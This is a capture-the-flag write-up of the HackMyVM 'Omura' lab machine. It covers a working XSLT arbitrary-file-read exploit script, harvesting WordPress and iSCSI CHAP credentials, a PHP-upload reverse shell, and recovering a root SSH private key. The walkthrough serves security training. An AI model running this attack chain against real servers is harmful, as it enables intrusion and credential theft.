---
date: 2025-03-15T13:35:29+08:00
title : 'HackMyVM-Omura'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.143.146 -p 22,80,3360 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-15 01:34 EDT
Nmap scan report for 192.168.143.146
Host is up (0.00093s latency).

PORT     STATE  SERVICE   VERSION
22/tcp   open   ssh       OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey:
|   3072 db:f9:46:e5:20:81:6c:ee:c7:25:08:ab:22:51:36:6c (RSA)
|   256 33:c0:95:64:29:47:23:dd:86:4e:e6:b8:07:33:67:ad (ECDSA)
|_  256 be:aa:6d:42:43:dd:7d:d4:0e:0d:74:78:c1:89:a1:36 (ED25519)
80/tcp   open   http      Apache httpd 2.4.54 ((Debian))
|_http-title: XSLT Transformation
|_http-server-header: Apache/2.4.54 (Debian)
3360/tcp closed kv-server
MAC Address: 08:00:27:CC:91:06 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Saxon-B是一个 Java 的处理引擎，可能开启了相应的安全功能，不能够进行RCE

```text
$ cat exp.py
import requests
import argparse

def generate_xsl(target_file):
    return f'''<xsl:stylesheet xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:abc="http://php.net/xsl" version="1.0">
<xsl:template match="/">
<xsl:value-of select="unparsed-text('{target_file}', 'utf-8')"/>
</xsl:template>
</xsl:stylesheet>'''

def main():
    url = 'http://192.168.143.146/process.php'
    parser = argparse.ArgumentParser(description='XSLT File Reader Exploit')
    parser.add_argument('-f', '--file', required=True, help='Target file path to read')
    args = parser.parse_args()

    xml_content = '''<?xml version="1.0" encoding="UTF-8"?>
<catalog>
    <cd>
        <title>CD Title</title>
        <artist>The artist</artist>
        <company>Da Company</company>
        <price>10000</price>
        <year>1760</year>
    </cd>
</catalog>'''

    files = {
        'xsl_file': ('exploit.xsl', generate_xsl(args.file), 'application/xslt+xml'),
        'xml_file': ('data.xml', xml_content, 'text/xml')
    }

    try:
        response = requests.post(url, files=files)
        print(f"Response Status Code: {response.status_code}")
        print("Response Content:")
        print(response.text)
    except requests.exceptions.RequestException as e:
        print(f"Request failed: {e}")

if __name__ == '__main__':
    main()

$ python exp.py -f /etc/passwd
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>root:x:0:0:root:/root:/bin/bashdaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologinbin:x:2:2:bin:/bin:/usr/sbin/nologinsys:x:3:3:sys:/dev:/usr/sbin/nologinsync:x:4:65534:sync:/bin:/bin/syncgames:x:5:60:games:/usr/games:/usr/sbin/nologinman:x:6:12:man:/var/cache/man:/usr/sbin/nologinlp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologinmail:x:8:8:mail:/var/mail:/usr/sbin/nologinnews:x:9:9:news:/var/spool/news:/usr/sbin/nologinuucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologinproxy:x:13:13:proxy:/bin:/usr/sbin/nologinwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologinbackup:x:34:34:backup:/var/backups:/usr/sbin/nologinlist:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologinirc:x:39:39:ircd:/run/ircd:/usr/sbin/nologingnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologinnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin_apt:x:100:65534::/nonexistent:/usr/sbin/nologinsystemd-network:x:101:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologinsystemd-resolve:x:102:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologinmessagebus:x:103:109::/nonexistent:/usr/sbin/nologinsystemd-timesync:x:104:110:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologinavahi-autoipd:x:105:113:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologinsshd:x:106:65534::/run/sshd:/usr/sbin/nologinsystemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologinmysql:x:107:115:MySQL Server,,,:/nonexistent:/bin/falseford:x:1000:1000:,,,:/home/ford:/bin/bash

$ python exp.py -f /var/www
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF
```

添加一个 hosts 文件

```text
192.168.143.146 omura.hmv

$ python exp.py -f /var/www/html/process.php
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>&lt;?phpif ($_SERVER['REQUEST_METHOD'] === 'POST') {    $xsl_file = $_FILES['xsl_file'];    if ($xsl_file['error'] !== UPLOAD_ERR_OK) {        exit('Error while uploading the XSL file.');    }    $xml_file = $_FILES['xml_file'];    if ($xml_file['error'] !== UPLOAD_ERR_OK) {        exit('Error while uploading the XML file.');    }    $xsl_path = tempnam(sys_get_temp_dir(), 'xsl');    $xml_path = tempnam(sys_get_temp_dir(), 'xml');    move_uploaded_file($xsl_file['tmp_name'], $xsl_path);    move_uploaded_file($xml_file['tmp_name'], $xml_path);    $command = "saxonb-xslt -xsl:{$xsl_path} {$xml_path}";    exec($command, $output, $return_value);    if ($return_value === 0) {        echo implode('', $output);    } else {        exit('Error during XSLT transformation.');    }}?&gt;


$ python exp.py -f /var/www/html/index.php
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>&lt;!DOCTYPE html&gt;&lt;html&gt;  &lt;head&gt;    &lt;meta charset="utf-8"&gt;    &lt;title&gt;XSLT Transformation&lt;/title&gt;  &lt;/head&gt;  &lt;body&gt;    &lt;h1&gt;Saxon-B-XSLT&lt;/h1&gt;    &lt;p&gt;      &lt;strong&gt; Saxon-B-XSLT is an XML transformation engine that allows converting XML files into different output formats, such as HTML, PDF, or even other XML files, using XSLT style sheets. &lt;/strong&gt;    &lt;/p&gt;    &lt;br&gt;&lt;br&gt;    &lt;form action="process.php" method="post" enctype="multipart/form-data"&gt;      &lt;label for="xsl_file"&gt;Choose XSL file :&lt;/label&gt;      &lt;input type="file" name="xsl_file" id="xsl_file"&gt;      &lt;br&gt;&lt;br&gt;      &lt;label for="xml_file"&gt;Choose XML file :&lt;/label&gt;      &lt;input type="file" name="xml_file" id="xml_file"&gt;      &lt;br&gt;&lt;br&gt;      &lt;input type="submit" value="Execute the transformation"&gt;    &lt;/form&gt;  &lt;/body&gt;&lt;/html&gt;


$ python exp.py -f /var/www/wordpress
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>index.phplicense.txtreadme.htmlwordpresswp-activate.phpwp-adminwp-blog-header.phpwp-comments-post.phpwp-config.phpwp-contentwp-cron.phpwp-includeswp-links-opml.phpwp-load.phpwp-login.phpwp-mail.phpwp-settings.phpwp-signup.phpwp-trackback.phpxmlrpc.php


$ python exp.py -f /var/www/wordpress/wp-config.php
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>&lt;?php&#xD;&#xD;// ** Database settings - You can get this info from your web host ** //&#xD;/** The name of the database for WordPress */&#xD;define( 'DB_NAME', 'wordpressdb' );&#xD;&#xD;/** Database username */&#xD;define( 'DB_USER', 'admin' );&#xD;&#xD;/** Database password */&#xD;define( 'DB_PASSWORD', 'dw42k25MiXT' );&#xD;&#xD;/** Database hostname */&#xD;define( 'DB_HOST', 'localhost' );&#xD;&#xD;/** Database charset to use in creating database tables. */&#xD;define( 'DB_CHARSET', 'utf8' );&#xD;&#xD;/** The database collate type. Don't change this if in doubt. */&#xD;define( 'DB_COLLATE', '' );&#xD;&#xD;/**#@+&#xD; * Authentication unique keys and salts.&#xD; *&#xD; * Change these to different unique phrases! You can generate these using&#xD; * the {@link https://api.wordpress.org/secret-key/1.1/salt/ WordPress.org secret-key service}.&#xD; *&#xD; * You can change these at any point in time to invalidate all existing cookies.&#xD; * This will force all users to have to log in again.&#xD; *&#xD; * @since 2.6.0&#xD; */&#xD;define( 'AUTH_KEY',         'put your unique phrase here' );&#xD;define( 'SECURE_AUTH_KEY',  'put your unique phrase here' );&#xD;define( 'LOGGED_IN_KEY',    'put your unique phrase here' );&#xD;define( 'NONCE_KEY',        'put your unique phrase here' );&#xD;define( 'AUTH_SALT',        'put your unique phrase here' );&#xD;define( 'SECURE_AUTH_SALT', 'put your unique phrase here' );&#xD;define( 'LOGGED_IN_SALT',   'put your unique phrase here' );&#xD;define( 'NONCE_SALT',       'put your unique phrase here' );&#xD;&#xD;/**#@-*/&#xD;&#xD;/**&#xD; * WordPress database table prefix.&#xD; *&#xD; * You can have multiple installations in one database if you give each&#xD; * a unique prefix. Only numbers, letters, and underscores please!&#xD; */&#xD;$table_prefix = 'wp_';&#xD;&#xD;/**&#xD; * For developers: WordPress debugging mode.&#xD; *&#xD; * Change this to true to enable the display of notices during development.&#xD; * It is strongly recommended that plugin and theme developers use WP_DEBUG&#xD; * in their development environments.&#xD; *&#xD; * For information on other constants that can be used for debugging,&#xD; * visit the documentation.&#xD; *&#xD; * @link https://wordpress.org/support/article/debugging-in-wordpress/&#xD; */&#xD;define( 'WP_DEBUG', false );&#xD;&#xD;/* Add any custom values between this line and the "stop editing" line. */&#xD;&#xD;&#xD;&#xD;/* That's all, stop editing! Happy publishing. */&#xD;&#xD;/** Absolute path to the WordPress directory. */&#xD;if ( ! defined( 'ABSPATH' ) ) {&#xD;       define( 'ABSPATH', __DIR__ . '/' );&#xD;}&#xD;&#xD;/** Sets up WordPress vars and included files. */&#xD;require_once ABSPATH . 'wp-settings.php';&#xD;
```

获得一组凭据: admin:dw42k25MiXT

```text
$ wfuzz --hw 76 -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -u http://omura.hmv/ -H "Host:FUZZ.omura.hmv"
=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000326:   200        127 L    1303 W     28732 Ch    "wordpress"
```

添加 hosts

```text
192.168.143.146 omura.hmv wordpress.omura.hmv
```

访问 http://wordpress.omura.hmv/wp-login.php

登录一下

传一个 php

```text
$ python exp.py -f /var/www/wordpress/wp-content/uploads/2025/03
Response Status Code: 200
Response Content:
<?xml version="1.0" encoding="UTF-8"?>2.php2-1.php2-2.php

$ pwncat-cs -lp 1234
$ curl 'http://wordpress.omura.hmv/wp-content/uploads/2025/03/2-2.php'

(remote) www-data@omura.hmv:/$ ss -tunlp
Netid      State       Recv-Q      Send-Q            Local Address:Port             Peer Address:Port      Process
udp        UNCONN      0           0                       0.0.0.0:68                    0.0.0.0:*
tcp        LISTEN      0           256                     0.0.0.0:3260                  0.0.0.0:*
tcp        LISTEN      0           80                    127.0.0.1:3306                  0.0.0.0:*
tcp        LISTEN      0           128                     0.0.0.0:22                    0.0.0.0:*
tcp        LISTEN      0           511                           *:80                          *:*
tcp        LISTEN      0           128                        [::]:22                       [::]:*

https://book.hacktricks.wiki/en/network-services-pentesting/3260-pentesting-iscsi.html#3260---pentesting-iscsi
```

在计算中，iSCSI 是 Internet Small Computer Systems Interface 的缩写，是一种基于互联网协议 (IP) 的存储网络标准，用于连接数据存储设施。它通过在 TCP/IP 网络上传输 SCSI 命令，提供对存储设备的块级访问。iSCSI 用于促进通过内部网的数据传输，并管理远程存储。它可以用于在局域网 (LAN)、广域网 (WAN) 或互联网中传输数据，并可以实现位置无关的数据存储和检索。

该协议允许客户端（称为发起者）向远程服务器上的存储设备（目标）发送 SCSI 命令（CDB）。它是一种存储区域网络 (SAN) 协议，允许组织将存储整合到存储阵列中，同时为客户端（如数据库和 Web 服务器）提供本地附加 SCSI 磁盘的幻觉。它主要与光纤通道竞争，但与通常需要专用电缆的传统光纤通道不同，iSCSI 可以通过现有网络基础设施在长

距离上运行。

```text
(remote) www-data@omura.hmv:/var/www/wordpress/wp-content$ cat /etc/rtslib-fb-target/saveconfig.json
{
  "fabric_modules": [],
  "storage_objects": [
    {
      "aio": false,
      "alua_tpgs": [
        {
          "alua_access_state": 0,
          "alua_access_status": 0,
          "alua_access_type": 3,
          "alua_support_active_nonoptimized": 1,
          "alua_support_active_optimized": 1,
          "alua_support_offline": 1,
          "alua_support_standby": 1,
          "alua_support_transitioning": 1,
          "alua_support_unavailable": 1,
          "alua_write_metadata": 0,
          "implicit_trans_secs": 0,
          "name": "default_tg_pt_gp",
          "nonop_delay_msecs": 100,
          "preferred": 0,
          "tg_pt_gp_id": 0,
          "trans_delay_msecs": 0
        }
      ],
      "attributes": {
        "alua_support": 1,
        "block_size": 512,
        "emulate_3pc": 1,
        "emulate_caw": 1,
        "emulate_dpo": 1,
        "emulate_fua_read": 1,
        "emulate_fua_write": 1,
        "emulate_model_alias": 1,
        "emulate_pr": 1,
        "emulate_rest_reord": 0,
        "emulate_tas": 1,
        "emulate_tpu": 0,
        "emulate_tpws": 0,
        "emulate_ua_intlck_ctrl": 0,
        "emulate_write_cache": 1,
        "enforce_pr_isids": 1,
        "force_pr_aptpl": 0,
        "is_nonrot": 0,
        "max_unmap_block_desc_count": 1,
        "max_unmap_lba_count": 8192,
        "max_write_same_len": 4096,
        "optimal_sectors": 16384,
        "pgr_support": 1,
        "pi_prot_format": 0,
        "pi_prot_type": 0,
        "pi_prot_verify": 0,
        "queue_depth": 128,
        "unmap_granularity": 1,
        "unmap_granularity_alignment": 0,
        "unmap_zeroes_data": 0
      },
      "dev": "/var/lib/iscsi_disks/disk01.img",
      "name": "disk01",
      "plugin": "fileio",
      "size": 5242880,
      "write_back": true,
      "wwn": "cf4b7be7-963a-45f6-af05-dc1cda66f993"
    }
  ],
  "targets": [
    {
      "fabric": "iscsi",
      "tpgs": [
        {
          "attributes": {
            "authentication": 0,
            "cache_dynamic_acls": 0,
            "default_cmdsn_depth": 64,
            "default_erl": 0,
            "demo_mode_discovery": 1,
            "demo_mode_write_protect": 1,
            "fabric_prot_type": 0,
            "generate_node_acls": 0,
            "login_keys_workaround": 1,
            "login_timeout": 15,
            "netif_timeout": 2,
            "prod_mode_write_protect": 0,
            "t10_pi": 0,
            "tpg_enabled_sendtargets": 1
          },
          "enable": true,
          "luns": [
            {
              "alias": "c8413cef8b",
              "alua_tg_pt_gp_name": "default_tg_pt_gp",
              "index": 0,
              "storage_object": "/backstores/fileio/disk01"
            }
          ],
          "node_acls": [
            {
              "attributes": {
                "dataout_timeout": 3,
                "dataout_timeout_retries": 5,
                "default_erl": 0,
                "nopin_response_timeout": 30,
                "nopin_timeout": 15,
                "random_datain_pdu_offsets": 0,
                "random_datain_seq_offsets": 0,
                "random_r2t_offsets": 0
              },
              "chap_password": "gTQynqDRAyqvny7AbpeZ1Vi6e",
              "chap_userid": "root",
              "mapped_luns": [
                {
                  "alias": "a8a39c9925",
                  "index": 0,
                  "tpg_lun": 0,
                  "write_protect": false
                }
              ],
              "node_wwn": "iqn.2023-02.omura.hmv:node01.initiator01"
            }
          ],
          "parameters": {
            "AuthMethod": "CHAP,None",
            "DataDigest": "CRC32C,None",
            "DataPDUInOrder": "Yes",
            "DataSequenceInOrder": "Yes",
            "DefaultTime2Retain": "20",
            "DefaultTime2Wait": "2",
            "ErrorRecoveryLevel": "0",
            "FirstBurstLength": "65536",
            "HeaderDigest": "CRC32C,None",
            "IFMarkInt": "Reject",
            "IFMarker": "No",
            "ImmediateData": "Yes",
            "InitialR2T": "Yes",
            "MaxBurstLength": "262144",
            "MaxConnections": "1",
            "MaxOutstandingR2T": "1",
            "MaxRecvDataSegmentLength": "8192",
            "MaxXmitDataSegmentLength": "262144",
            "OFMarkInt": "Reject",
            "OFMarker": "No",
            "TargetAlias": "LIO Target"
          },
          "portals": [
            {
              "ip_address": "0.0.0.0",
              "iser": false,
              "offload": false,
              "port": 3260
            }
          ],
          "tag": 1
        }
      ],
      "wwn": "iqn.2023-02.omura.hmv:target01"
    }
  ]
}

$ sudo cat /etc/iscsi/initiatorname.iscsi
## DO NOT EDIT OR REMOVE THIS FILE!
## If you remove this file, the iSCSI daemon will not start.
## If you change the InitiatorName, existing access control lists
## may reject this initiator.  The InitiatorName must be unique
## for each iSCSI initiator.  Do NOT duplicate iSCSI InitiatorNames.
InitiatorName=iqn.2023-02.omura.hmv:node01.initiator01

$ sudo nvim /etc/iscsi/iscsid.conf

$ sudo systemctl restart iscsid open-iscsi.service

$ sudo iscsiadm -m discovery -t sendtargets -p omura.hmv
192.168.143.146:3260,1 iqn.2023-02.omura.hmv:target01

$ sudo iscsiadm -m node --login
Logging in to [iface: default, target: iqn.2023-02.omura.hmv:target01, portal: 192.168.143.146,3260]
Login to [iface: default, target: iqn.2023-02.omura.hmv:target01, portal: 192.168.143.146,3260] successful.

[3:50:44] dingtom@192.168.143.182:~ $ lsblk
NAME   MAJ:MIN RM  SIZE RO TYPE MOUNTPOINTS
sda      8:0    0  100G  0 disk
├─sda1   8:1    0 94.9G  0 part /
├─sda2   8:2    0    1K  0 part
└─sda5   8:5    0  5.1G  0 part [SWAP]
sdb      8:16   0    5M  0 disk

$ mkdir disk
$ sudo mount /dev/sdb /home/dingtom/disk
$ cd disk; ls -al
```

总计 8

drwxr-xr-x  2 root    root    1024 2023年 2月11日 .

drwx------ 43 dingtom dingtom 4096  3月15日 03:52 ..

-rw-------  1 root    root    2602 2023年 2月11日 id_rsa

```text
[3:52:03] dingtom@192.168.143.182:~/disk $ sudo cat id_rsa
-----BEGIN OPENSSH PRIVATE KEY-----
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
-----END OPENSSH PRIVATE KEY-----

[3:54:48] dingtom@192.168.143.182:~ $ chmod 600 id_rsa


[3:54:58] dingtom@192.168.143.182:~ $ ssh-keygen -y -f id_rsa
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQClkpgfD9QdXaKKvIQpJ1ZEjqOHJB00TVbxreSZKN7/CRGzYxEbcIFKge7ZMR0pg1TzOrGiu0v5pX1S0C8so0LYSnEjW8p42uBe7VQuMxg+7DPPLU76O2tm11XT313okWPVr1BZ1gn4+rER1TYRm+Op+fyVN/+tim6CVP1AB6i5I8Xvnc/ikfPchCIGTtKeCiBBCuG/hU18fbvcN+s7Lfx7u/rlPbC68UK+qxw5dufMqCEJy49jy80QOCnDpqeMdPhWgN+C5dmGd7We2wFoEbphwiAZMhtA164Oou16s9NDLbYXpPgWTaT0Mvqoz23AZ0krduOmFYX//B2gV36IjFmVRym2AaExQZs8ut/MqZCGeh0jhIgMd5Xo7XtLORUFGYrU8uk+kzssW65GMkKxLrRT+KB1UZv0AwBwETzE0m3WzGNzxf5A55E2HVVvYuR/GQgVtPyIUN3wRUJiwh0/6w0WgLL5VcgKLn/4mlX2Tq9JSDex7/oHaiitmkOFJZaJ6HM= root@debian
```

这个ssh设置了只能内部登录

```text
>content/uploads/2025/03$ ssh -i id_rsa root@localhost
The authenticity of host 'localhost (::1)' can't be established.
ECDSA key fingerprint is SHA256:+ckLANZQ/YnjlcBKT4ZXwxBF3IjkBDvZ9IaPV+AOa7U.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Could not create directory '/var/www/.ssh' (Permission denied).
Failed to add the host to the list of known hosts (/var/www/.ssh/known_hosts).
Linux omura.hmv 5.10.0-21-amd64 #1 SMP Debian 5.10.162-1 (2023-01-21) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
root@omura:~# id
uid=0(root) gid=0(root) groupes=0(root)

root@omura:~# cat root.txt
052cf26a6e7e33790391c0d869e2e40c

root@omura:/home/ford# cat user.txt
cf7ddf6fa6393b8e7aef2396451fefdd
```
